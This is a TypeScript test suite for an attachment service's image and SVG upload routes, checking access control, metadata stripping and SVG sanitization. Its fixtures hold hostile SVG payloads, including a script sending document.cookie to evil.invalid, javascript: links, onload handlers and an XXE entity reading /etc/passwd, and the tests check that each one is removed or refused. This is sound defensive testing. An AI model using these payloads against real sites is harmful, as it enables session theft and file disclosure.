import { createHash } from "node:crypto";
import { mkdtemp, readdir, rmdir, unlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { afterEach, describe, expect, it, vi } from "vitest";

import type { WithActor } from "../../database/index.ts";
import { createDatabases, createLayers, startServer, type Running } from "../index.ts";

import { createAttachmentBytesReaderFor, createAttachmentRoutes } from "./index.ts";
import {
  cameraTiff,
  CLEAN_JPEG,
  CLEAN_PNG,
  GPS_LATITUDE,
  JPEG_BROKEN_AFTER_SCAN,
  JPEG_TRUNCATED_EXIF,
  JPEG_ORIENTATION_6_STORED,
  JPEG_ORIENTATION_6_WITH_GPS,
  JPEG_WITH_GPS,
  jpegWithExif,
  PNG_WITH_TEXT,
} from "./metadata.fixture.ts";
import { createAttachments } from "./service.ts";
import { attachmentStorage } from "./storage.ts";

const ORIGIN = "https://ductura.example.invalid";
const ASSIGNMENT = "00000000-0000-4000-8000-000000000020";
const ATTACHMENT = "00000000-0000-4000-8000-000000000010";
const OWNER = "A".repeat(43);
const READER = "B".repeat(43);
const UNRELATED = "C".repeat(43);
const ENDED = "D".repeat(43);
const PNG =
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAAAXNSR0IArs4c6QAAAARnQU1BAACxjwv8YQUAAAAJcEhZcwAADsMAAA7DAcdvqGQAAAANSURBVBhXY2BgYGAAAAAFAAGKM+MAAAAAAElFTkSuQmCC";
const JPEG =
  "/9j/4AAQSkZJRgABAQEAYABgAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/2wBDAQkJCQwLDBgNDRgyIRwhMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjL/wAARCAABAAEDASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6/9oADAMBAAIRAxEAPwD5/ooooA//2Q==";
const cookie = (token: string) => `__Host-ductus_session=${token}`;

let running: Running | undefined;
let directory: string | undefined;

afterEach(async () => {
  await running?.close();
  if (directory !== undefined) {
    for (const name of await readdir(directory)) await unlink(join(directory, name));
    await rmdir(directory);
    directory = undefined;
  }
});

type AttachmentRow = { id: string; storageRef: string; sha256: string };

type Sizes = NonNullable<Parameters<typeof createAttachmentRoutes>[2]>;

/** A faculty image limit of `maxBytes` for every work, or a reader that cannot tell. */
const imageLimit = (maxBytes: number | "unavailable"): Sizes => ({
  forDocument: () => Promise.resolve("unavailable"),
  forImage: () =>
    Promise.resolve(
      maxBytes === "unavailable"
        ? "unavailable"
        : {
            kind: "image",
            maxBytes,
            ceilingBytes: 5 * 1024 * 1024,
            configuredBytes: maxBytes,
            source: "work_type",
            capped: false,
          },
    ),
});

/** `withheldFrom`: who may not be told who made the work. `blurred`: whether the file the database serves is a blurred copy. */
async function fixture(sizes?: Sizes, withheldFrom?: string, blurred = false) {
  const root = await mkdtemp(join(tmpdir(), "ductura-attachments-"));
  directory = root;
  const env: NodeJS.ProcessEnv = {};
  env.DUCTURA_ATTACHMENT_DIRECTORY = root;
  const storage = attachmentStorage(env, root);
  const put = vi.fn(storage.put);
  const read = vi.fn(storage.read);
  let saved: AttachmentRow | undefined;
  const links: Record<string, unknown>[] = [];
  const origins: Record<string, unknown>[] = [];
  const withActor: WithActor = async (token, run) => {
    let pending: AttachmentRow | undefined;
    const result = await run({
      async query<Row>(sql: string, values?: readonly unknown[]) {
        const args = values ?? [];
        const add = sql.includes("institution.add_work_attachment(");
        if (token === ENDED) throw Object.assign(new Error("closed session"), { code: "ZD401" });
        if (sql.includes("collaboration.work_refs_hide(")) {
          const withheld = args[0] === ASSIGNMENT && token === withheldFrom;
          return { rows: [{ withheld } as Row], rowCount: 1 };
        }
        if (sql.includes("_attachment_origin")) {
          if (token !== OWNER) throw Object.assign(new Error("no relation"), { code: "ZD403" });
          if (sql.includes("my_attachment_origins("))
            return { rows: origins as Row[], rowCount: origins.length };
          const [attachmentId, originalSha256, takenAt, removed] = args;
          const created = origins.length === 0;
          if (created) origins.push({ attachmentId, originalSha256, takenAt, removed });
          return { rows: [{ attachmentId, created } as Row], rowCount: 1 };
        }
        if (sql.includes("_attachment_blur")) {
          if (token !== OWNER || args[0] !== ASSIGNMENT)
            throw Object.assign(new Error("no relation"), { code: "ZD403" });
          if (sql.includes("my_attachment_blurs("))
            return { rows: links as Row[], rowCount: links.length };
          const [, copyId, originalId] = args;
          if (copyId === originalId)
            throw Object.assign(new Error("a pair that cannot be"), { code: "ZD422" });
          const created = !links.some((link) => link.copyId === copyId);
          const createdAt = new Date("2026-11-20T10:00:00.000Z");
          if (created) links.push({ copyId, originalId, originalInSubmission: false, createdAt });
          return { rows: [{ copyId, originalId, created } as Row], rowCount: 1 };
        }
        if (
          add
            ? token !== OWNER || args[0] !== ASSIGNMENT
            : token === UNRELATED || args[0] !== saved?.id
        ) {
          throw Object.assign(new Error("no relation"), { code: "ZD403" });
        }
        const [assignmentId, mediaType, byteSize, sha256, storageRef, pixelWidth, pixelHeight] =
          args;
        if (add && sha256 !== saved?.sha256) {
          pending = {
            id: ATTACHMENT,
            assignmentId,
            studentId: ASSIGNMENT,
            mediaType,
            byteSize,
            sha256,
            storageRef,
            pixelWidth,
            pixelHeight,
            createdAt: new Date("2026-11-20T10:00:00.000Z"),
          } as AttachmentRow;
        }
        const row = { ...(pending ?? saved), created: pending !== undefined, blurred };
        return { rows: [row as Row], rowCount: 1 };
      },
    });
    saved = pending ?? saved;
    return result;
  };
  const currentActor = async (token: string) =>
    token === ENDED
      ? { userId: null, institutionId: null }
      : { userId: ASSIGNMENT, institutionId: ASSIGNMENT };
  running = await startServer({
    host: "127.0.0.1",
    port: 0,
    databases: createDatabases(),
    layers: createLayers({ expectedOrigin: ORIGIN }),
    routes: createAttachmentRoutes(
      createAttachments(withActor, { put, read }),
      {
        currentActor,
        currentActorWithInstitution: async (token) => ({
          ...(await currentActor(token)),
          institutionSlug: null,
        }),
      },
      sizes,
    ),
  });
  const api = `http://127.0.0.1:${running.port}/api/v1`;
  return {
    upload: (imageBase64: string, token = OWNER, origin = ORIGIN) =>
      fetch(`${api}/student/assignments/${ASSIGNMENT}/attachments`, {
        method: "POST",
        headers: { origin, cookie: cookie(token), "content-type": "application/json" },
        body: JSON.stringify({ imageBase64 }),
      }),
    download: (token: string) =>
      fetch(`${api}/work-attachments/${ATTACHMENT}`, { headers: { cookie: cookie(token) } }),
    uploadSvg: (svg: string | Buffer, token = OWNER) =>
      fetch(`${api}/student/assignments/${ASSIGNMENT}/attachments/svg`, {
        method: "POST",
        headers: { origin: ORIGIN, cookie: cookie(token), "content-type": "application/json" },
        body: JSON.stringify({ svgBase64: Buffer.from(svg).toString("base64") }),
      }),
    downloadSvg: (token: string) =>
      fetch(`${api}/work-attachments/${ATTACHMENT}/svg`, { headers: { cookie: cookie(token) } }),
    markBlurred: (body: unknown, token = OWNER, origin = ORIGIN) =>
      fetch(`${api}/student/assignments/${ASSIGNMENT}/attachments/blurs`, {
        method: "POST",
        headers: { origin, cookie: cookie(token), "content-type": "application/json" },
        body: JSON.stringify(body),
      }),
    blurs: (token = OWNER) =>
      fetch(`${api}/student/assignments/${ASSIGNMENT}/attachments/blurs`, {
        headers: { cookie: cookie(token) },
      }),
    origins: (token = OWNER) =>
      fetch(`${api}/student/assignments/${ASSIGNMENT}/attachments/origins`, {
        headers: { cookie: cookie(token) },
      }),
    /** What an export gets for this reader. */
    imageFor: (token: string) =>
      createAttachmentBytesReaderFor({ withActor }, env, root)(token, ATTACHMENT),
    corrupt: () => writeFile(join(root, saved!.storageRef), "damaged bytes"),
    /** Stored bytes that did not come through the sanitizer, with a matching record. */
    plant: async (bytes: Buffer) => {
      await writeFile(join(root, saved!.storageRef), bytes);
      saved = {
        ...saved!,
        sha256: createHash("sha256").update(bytes).digest("hex"),
        byteSize: bytes.length,
      } as AttachmentRow;
    },
    put,
    read,
  };
}

it.each([
  ["image/png", PNG],
  ["image/jpeg", JPEG],
])(
  "stores a verified %s once and reads it for the owner and reader",
  async (mediaType, imageBase64) => {
    const { upload, download, put } = await fixture();
    const answer = await upload(imageBase64);
    const bytes = Buffer.from(imageBase64, "base64");
    const metadata = {
      attachmentId: ATTACHMENT,
      attachmentSha256: createHash("sha256").update(bytes).digest("hex"),
      mediaType,
      byteSize: bytes.length,
      pixelWidth: 1,
      pixelHeight: 1,
    };
    expect(answer.status).toBe(200);
    expect(await answer.json()).toEqual({ ...metadata, created: true });
    expect(await (await upload(imageBase64)).json()).toEqual({ ...metadata, created: false });
    expect(put).toHaveBeenCalledTimes(1);
    for (const token of [OWNER, READER]) {
      const answer = await download(token);
      expect(answer.headers.get("cache-control")).toBe("no-store");
      expect(await answer.json()).toEqual({ ...metadata, imageBase64 });
    }
  },
);

it("enforces the session, write origin and work relationship before storage I/O", async () => {
  const { upload, download, put, read } = await fixture();
  expect((await upload(PNG, ENDED)).status).toBe(401);
  expect((await upload(PNG, OWNER, "https://other.example.invalid")).status).toBe(403);
  expect((await upload(PNG, READER)).status).toBe(404);
  expect(put).not.toHaveBeenCalled();
  expect((await upload(PNG)).status).toBe(200);
  expect((await download(UNRELATED)).status).toBe(404);
  expect((await download(ENDED)).status).toBe(401);
  expect(read).not.toHaveBeenCalled();
});

it("refuses non-images, an oversize decoded image and altered stored bytes", async () => {
  const { upload, download, corrupt, put } = await fixture();
  expect((await upload(Buffer.from("Izmišljeni tekst").toString("base64"))).status).toBe(422);
  expect((await upload(PNG.slice(0, -16))).status).toBe(422);
  expect((await upload(Buffer.alloc(5 * 1024 * 1024 + 1).toString("base64"))).status).toBe(413);
  expect((await upload(Buffer.alloc(5 * 1024 * 1024 + 2).toString("base64"))).status).toBe(413);
  expect(put).not.toHaveBeenCalled();
  put.mockRejectedValueOnce(new Error("disk unavailable"));
  expect((await upload(PNG)).status).toBe(503);
  expect((await download(OWNER)).status).toBe(404);
  expect((await upload(PNG)).status).toBe(200);
  await corrupt();
  expect((await download(OWNER)).status).toBe(503);
});

it.each([
  ["image/jpeg", JPEG_WITH_GPS, CLEAN_JPEG],
  ["image/jpeg", JPEG_ORIENTATION_6_WITH_GPS, JPEG_ORIENTATION_6_STORED],
  ["image/png", PNG_WITH_TEXT, CLEAN_PNG],
])("stores and returns a %s without its metadata", async (mediaType, sent, clean) => {
  const { upload, download, put } = await fixture();
  const answer = await upload(sent.toString("base64"));
  const metadata = {
    attachmentId: ATTACHMENT,
    attachmentSha256: createHash("sha256").update(clean).digest("hex"),
    mediaType,
    byteSize: clean.length,
    pixelWidth: 1,
    pixelHeight: 1,
  };
  expect(answer.status).toBe(200);
  expect(await answer.json()).toEqual({ ...metadata, created: true });
  const stored = put.mock.calls[0]![1];
  expect(stored.equals(clean)).toBe(true);
  expect(stored.includes(GPS_LATITUDE)).toBe(false);
  expect(await (await download(OWNER)).json()).toEqual({
    ...metadata,
    imageBase64: clean.toString("base64"),
  });
  // The same picture without metadata is the same stored attachment.
  expect(await (await upload(clean.toString("base64"))).json()).toEqual({
    ...metadata,
    created: false,
  });
  expect(put).toHaveBeenCalledTimes(1);
});

it("refuses a malformed JPEG with the same error before storage I/O", async () => {
  const { upload, put } = await fixture();
  const notImage = await upload(Buffer.from("Izmišljeni tekst").toString("base64"));
  const refusal = { ...((await notImage.json()) as object), requestId: expect.any(String) };
  for (const broken of [JPEG_TRUNCATED_EXIF, JPEG_BROKEN_AFTER_SCAN]) {
    const answer = await upload(broken.toString("base64"));
    expect(answer.status).toBe(notImage.status);
    expect(await answer.json()).toEqual(refusal);
  }
  expect(put).not.toHaveBeenCalled();
});

// SLIKA-SVG-SRV: invented drawings; the hostile parts are the usual SVG attack forms.
const HOSTILE_SVG =
  '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="40" height="20">' +
  '<script>fetch("https://evil.invalid/?c="+document.cookie)</script>' +
  '<foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="javascript:alert(1)"/></foreignObject>' +
  '<image href="https://evil.invalid/track.png"/>' +
  '<rect width="10" height="10" fill="url(https://evil.invalid/p#g)" onload="alert(1)"/>' +
  '<a xlink:href="javascript:alert(1)"><circle r="3" fill="#123456"/></a></svg>';
const CLEAN_SVG =
  '<svg xmlns="http://www.w3.org/2000/svg" width="40" height="20">' +
  '<rect width="10" height="10"/><circle r="3" fill="#123456"/></svg>';

it("stores only the sanitized SVG, answers what was left out and reads it on the SVG route", async () => {
  const { uploadSvg, downloadSvg, download, put } = await fixture();
  const answer = await uploadSvg(HOSTILE_SVG);
  const clean = Buffer.from(CLEAN_SVG);
  const metadata = {
    attachmentId: ATTACHMENT,
    attachmentSha256: createHash("sha256").update(clean).digest("hex"),
    mediaType: "image/svg+xml",
    byteSize: clean.length,
    pixelWidth: 40,
    pixelHeight: 20,
  };
  expect(answer.status).toBe(200);
  expect(await answer.json()).toEqual({ ...metadata, created: true, removedParts: 6 });
  expect(put.mock.calls[0]![1].equals(clean)).toBe(true);
  // The clean file again is the same attachment; nothing more is left out.
  expect(await (await uploadSvg(CLEAN_SVG)).json()).toEqual({
    ...metadata,
    created: false,
    removedParts: 0,
  });
  expect(put).toHaveBeenCalledTimes(1);
  for (const token of [OWNER, READER]) {
    const read = await downloadSvg(token);
    expect(read.headers.get("cache-control")).toBe("no-store");
    expect(await read.json()).toEqual({ ...metadata, svgBase64: clean.toString("base64") });
  }
  // The PNG/JPEG route never hands an SVG to a client or the export.
  expect((await download(OWNER)).status).toBe(404);
  expect((await downloadSvg(UNRELATED)).status).toBe(404);
  expect((await downloadSvg(ENDED)).status).toBe(401);
});

it("never serves stored SVG bytes the sanitizer would change, even with a matching record", async () => {
  const { uploadSvg, downloadSvg, plant } = await fixture();
  expect((await uploadSvg(CLEAN_SVG)).status).toBe(200);
  await plant(Buffer.from(HOSTILE_SVG));
  const answer = await downloadSvg(OWNER);
  expect(answer.status).toBe(503);
  expect(await answer.text()).not.toContain("script");
});

describe("a reader from whom the names are withheld", () => {
  const sizeAndHash = (bytes: Buffer) => ({
    byteSize: bytes.length,
    attachmentSha256: createHash("sha256").update(bytes).digest("hex"),
  });
  const DESCRIBED_SVG =
    '<svg xmlns="http://www.w3.org/2000/svg" width="40" height="20"><title>Crta Izmisljen Autor</title>' +
    '<g><desc>Izmisljen opis</desc><circle r="3"/></g></svg>';
  const PLAIN_SVG =
    '<svg xmlns="http://www.w3.org/2000/svg" width="40" height="20"><g><circle r="3"/></g></svg>';

  it("gets an SVG without what its author wrote about it", async () => {
    const { uploadSvg, downloadSvg } = await fixture(undefined, READER);
    expect((await uploadSvg(DESCRIBED_SVG)).status).toBe(200);
    const answers = { [READER]: PLAIN_SVG, [OWNER]: DESCRIBED_SVG };
    for (const [token, expected] of Object.entries(answers)) {
      const bytes = Buffer.from(expected);
      const answer = (await (await downloadSvg(token)).json()) as { svgBase64: string };
      expect(Buffer.from(answer.svgBase64, "base64").toString()).toBe(expected);
      expect(answer).toMatchObject(sizeAndHash(bytes));
    }
  });

  it.each([
    [JPEG_WITH_GPS, CLEAN_JPEG],
    [PNG_WITH_TEXT, CLEAN_PNG],
  ])("gets a picture stored before metadata was removed without it", async (old, clean) => {
    const { upload, download, plant } = await fixture(undefined, READER);
    expect((await upload(clean.toString("base64"))).status).toBe(200);
    await plant(old);
    for (const [token, expected] of [
      [READER, clean],
      [OWNER, old],
    ] as const) {
      expect(await (await download(token)).json()).toMatchObject({
        ...sizeAndHash(expected),
        imageBase64: expected.toString("base64"),
      });
    }
  });

  it("gets a picture with nothing to leave out as it is stored", async () => {
    const { upload, download } = await fixture(undefined, READER);
    expect((await upload(PNG)).status).toBe(200);
    expect(await (await download(READER)).json()).toEqual(await (await download(OWNER)).json());
  });

  it("gets nothing of a stored file that cannot be read well enough", async () => {
    const { upload, download, plant } = await fixture(undefined, READER);
    expect((await upload(JPEG)).status).toBe(200);
    await plant(JPEG_TRUNCATED_EXIF);
    expect((await download(READER)).status).toBe(404);
  });
});

// ED-POB-142-SRV: who gets which file is decided in the database (pgTAP 583); here only what the routes say.
describe("blurred copies", () => {
  const COPY = "00000000-0000-4000-8000-000000000011";

  it("marks a copy once and lists it for its author only", async () => {
    const { markBlurred, blurs } = await fixture();
    const link = { copyAttachmentId: COPY, originalAttachmentId: ATTACHMENT };
    const answer = await markBlurred(link);
    expect(answer.status).toBe(200);
    expect(answer.headers.get("cache-control")).toBe("no-store");
    expect(await answer.json()).toEqual({ ...link, created: true });
    expect(await (await markBlurred(link)).json()).toEqual({ ...link, created: false });
    expect(await (await blurs()).json()).toEqual({
      blurs: [
        { ...link, originalInSubmittedVersion: false, createdAt: "2026-11-20T10:00:00.000Z" },
      ],
    });
    for (const token of [READER, UNRELATED]) {
      expect((await markBlurred(link, token)).status).toBe(404);
      expect((await blurs(token)).status).toBe(404);
    }
    expect((await markBlurred(link, ENDED)).status).toBe(401);
    expect((await blurs(ENDED)).status).toBe(401);
  });

  it("takes null for an original that stayed on the device and refuses everything else", async () => {
    const { markBlurred, blurs } = await fixture();
    const link = { copyAttachmentId: COPY, originalAttachmentId: null };
    expect((await markBlurred(link, OWNER, "https://other.example.invalid")).status).toBe(403);
    for (const body of [
      { copyAttachmentId: COPY },
      { ...link, copyAttachmentId: null },
      { ...link, originalAttachmentId: "slika" },
      { ...link, verified: true },
      { ...link, originalAttachmentId: COPY },
    ]) {
      expect((await markBlurred(body)).status).toBe(422);
    }
    expect(await (await blurs()).json()).toEqual({ blurs: [] });
    expect(await (await markBlurred(link)).json()).toEqual({ ...link, created: true });
  });

  it("says that the picture is a blurred copy, and nothing when it is not", async () => {
    const copy = await fixture(undefined, undefined, true);
    expect((await copy.upload(PNG)).status).toBe(200);
    expect(await (await copy.download(READER)).json()).toMatchObject({ blurred: true });
  });

  it("hands an export the copy with the hash recorded for it", async () => {
    for (const blurred of [true, false]) {
      const { upload, imageFor } = await fixture(undefined, undefined, blurred);
      const { attachmentSha256 } = (await (await upload(PNG)).json()) as {
        attachmentSha256: string;
      };
      expect(await imageFor(READER)).toEqual({
        bytes: Buffer.from(PNG, "base64"),
        ...(blurred ? { servedSha256: attachmentSha256 } : {}),
      });
      expect(await imageFor(UNRELATED)).toBeNull();
    }
  });
});

it("reads no PNG on the SVG route", async () => {
  const { upload, downloadSvg } = await fixture();
  expect((await upload(PNG)).status).toBe(200);
  expect((await downloadSvg(OWNER)).status).toBe(404);
});

it("refuses an SVG that cannot be read whole, a DTD, a PNG and more than 512 KiB before storage I/O", async () => {
  const { uploadSvg, put } = await fixture();
  for (const sent of [
    "<svg>",
    '<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg">&x;</svg>',
    '<html xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></html>',
    Buffer.from(PNG, "base64"),
  ]) {
    expect((await uploadSvg(sent)).status).toBe(422);
  }
  expect((await uploadSvg(Buffer.alloc(512 * 1024 + 1, 0x20))).status).toBe(413);
  expect((await uploadSvg(CLEAN_SVG, READER)).status).toBe(404);
  expect((await uploadSvg(CLEAN_SVG, ENDED)).status).toBe(401);
  expect(put).not.toHaveBeenCalled();
});

it("refuses with 413 an SVG whose sanitized bytes are one over the faculty's image limit", async () => {
  const clean = Buffer.from(CLEAN_SVG);
  const { uploadSvg, put } = await fixture(imageLimit(clean.length - 1));
  expect((await uploadSvg(HOSTILE_SVG)).status).toBe(413);
  expect(put).not.toHaveBeenCalled();
});

it("stores an SVG whose sanitized bytes are exactly the faculty's limit, though more was sent", async () => {
  const clean = Buffer.from(CLEAN_SVG);
  expect(Buffer.byteLength(HOSTILE_SVG)).toBeGreaterThan(clean.length);
  const { uploadSvg, put } = await fixture(imageLimit(clean.length));
  expect((await uploadSvg(HOSTILE_SVG)).status).toBe(200);
  expect(put.mock.calls[0]![1].equals(clean)).toBe(true);
});

it("keeps 512 KiB as the SVG bound when the faculty allows more", async () => {
  const { uploadSvg } = await fixture(imageLimit(5 * 1024 * 1024));
  expect((await uploadSvg(Buffer.alloc(512 * 1024 + 1, 0x20))).status).toBe(413);
});

it("answers 503 and stores nothing when the faculty's limit cannot be read", async () => {
  const { uploadSvg, put } = await fixture(imageLimit("unavailable"));
  expect((await uploadSvg(CLEAN_SVG)).status).toBe(503);
  expect(put).not.toHaveBeenCalled();
});

// SL-1: the used space of a work, on its own withActor that answers the list RPC.
describe("attachments/usage", () => {
  const UNKNOWN = "00000000-0000-4000-8000-000000000099";
  const image = (n: number, mediaType: string, byteSize: number) => ({
    id: `00000000-0000-4000-8000-0000000001${String(n).padStart(2, "0")}`,
    mediaType,
    byteSize,
    sha256: String(n).repeat(64),
    pixelWidth: null,
    pixelHeight: null,
    storageRef: `izmisljeno-${n}`,
    blurred: false,
    createdAt: new Date("2026-12-27T10:00:00.000Z"),
  });

  async function usageServer(rows: unknown[], failure?: Error) {
    const asked: (readonly unknown[])[] = [];
    const withActor: WithActor = (token, run) =>
      run({
        query<Row>(sql: string, values: readonly unknown[] = []) {
          expect(sql).toContain("institution.work_attachments(");
          asked.push(values);
          if (failure !== undefined) return Promise.reject(failure);
          if (token === ENDED)
            return Promise.reject(Object.assign(new Error("closed session"), { code: "ZD401" }));
          if (token !== OWNER || values[0] !== ASSIGNMENT)
            return Promise.reject(Object.assign(new Error("no relation"), { code: "ZD403" }));
          return Promise.resolve({ rows: rows as Row[], rowCount: rows.length });
        },
      });
    const storage = { put: vi.fn(), read: vi.fn() };
    running = await startServer({
      host: "127.0.0.1",
      port: 0,
      databases: createDatabases(),
      layers: createLayers({ expectedOrigin: ORIGIN }),
      routes: createAttachmentRoutes(createAttachments(withActor, storage), {
        currentActor: () => Promise.reject(new Error("not asked")),
        currentActorWithInstitution: () => Promise.reject(new Error("not asked")),
      }),
    });
    const usage = (token?: string, assignment = ASSIGNMENT) =>
      fetch(
        `http://127.0.0.1:${running!.port}/api/v1/student/assignments/${assignment}/attachments/usage`,
        token === undefined ? {} : { headers: { cookie: cookie(token) } },
      );
    return { usage, asked, storage };
  }

  it("answers zero and the bounds for a work without images", async () => {
    const { usage } = await usageServer([]);
    const answer = await usage(OWNER);
    expect(answer.status).toBe(200);
    expect(answer.headers.get("cache-control")).toBe("no-store");
    expect(await answer.json()).toEqual({
      usedBytes: 0,
      count: 0,
      maxBytes: 104_857_600,
      maxCount: 200,
    });
  });

  it("adds PNG, JPEG and SVG of the caller's own work and reads no stored file", async () => {
    const { usage, asked, storage } = await usageServer([
      image(1, "image/png", 5_242_880),
      image(2, "image/jpeg", 2048),
      image(3, "image/svg+xml", 95),
    ]);
    expect(await (await usage(OWNER)).json()).toEqual({
      usedBytes: 5_245_023,
      count: 3,
      maxBytes: 104_857_600,
      maxCount: 200,
    });
    expect(asked).toEqual([[ASSIGNMENT, null]]);
    expect(storage.read).not.toHaveBeenCalled();
  });

  it("gives everyone else one 404, no session 401 and a failed read 503", async () => {
    const { usage } = await usageServer([image(1, "image/png", 2048)]);
    const bodies: unknown[] = [];
    for (const answer of [
      await usage(READER),
      await usage(UNRELATED),
      await usage(OWNER, UNKNOWN),
      await usage(OWNER, "zadatak"),
    ]) {
      expect(answer.status).toBe(404);
      bodies.push({ ...((await answer.json()) as object), requestId: "" });
    }
    expect(new Set(bodies.map((body) => JSON.stringify(body))).size).toBe(1);
    expect((await usage()).status).toBe(401);
    expect((await usage(ENDED)).status).toBe(401);
    await running?.close();
    const broken = await usageServer([], new Error("connection lost"));
    expect((await broken.usage(OWNER)).status).toBe(503);
  });
});

// TEH-88: nobody downloads the data of the camera; its owner still sees when the picture was taken.
describe("origins", () => {
  it("shows the owner the time and hash of the original, and stores neither in the picture", async () => {
    const { upload, download, origins } = await fixture(undefined, READER);
    const sent = jpegWithExif(cameraTiff("2026:11:14 16:32:05"));
    expect((await upload(sent.toString("base64"))).status).toBe(200);
    for (const token of [OWNER, READER]) {
      const { imageBase64 } = (await (await download(token)).json()) as { imageBase64: string };
      const picture = Buffer.from(imageBase64, "base64");
      expect(picture.includes("Exif")).toBe(false);
      expect(picture.includes("2026:11:14")).toBe(false);
    }
    const answer = await origins();
    expect(answer.status).toBe(200);
    expect(answer.headers.get("cache-control")).toBe("no-store");
    expect(await answer.json()).toEqual({
      origins: [
        {
          attachmentId: ATTACHMENT,
          originalSha256: createHash("sha256").update(sent).digest("hex"),
          takenAt: "2026-11-14T16:32:05",
          removed: ["device", "time"],
        },
      ],
    });
  });

  it("is shown to nobody else", async () => {
    const { upload, origins } = await fixture();
    expect((await upload(JPEG)).status).toBe(200);
    for (const token of [READER, UNRELATED]) expect((await origins(token)).status).toBe(404);
  });
});
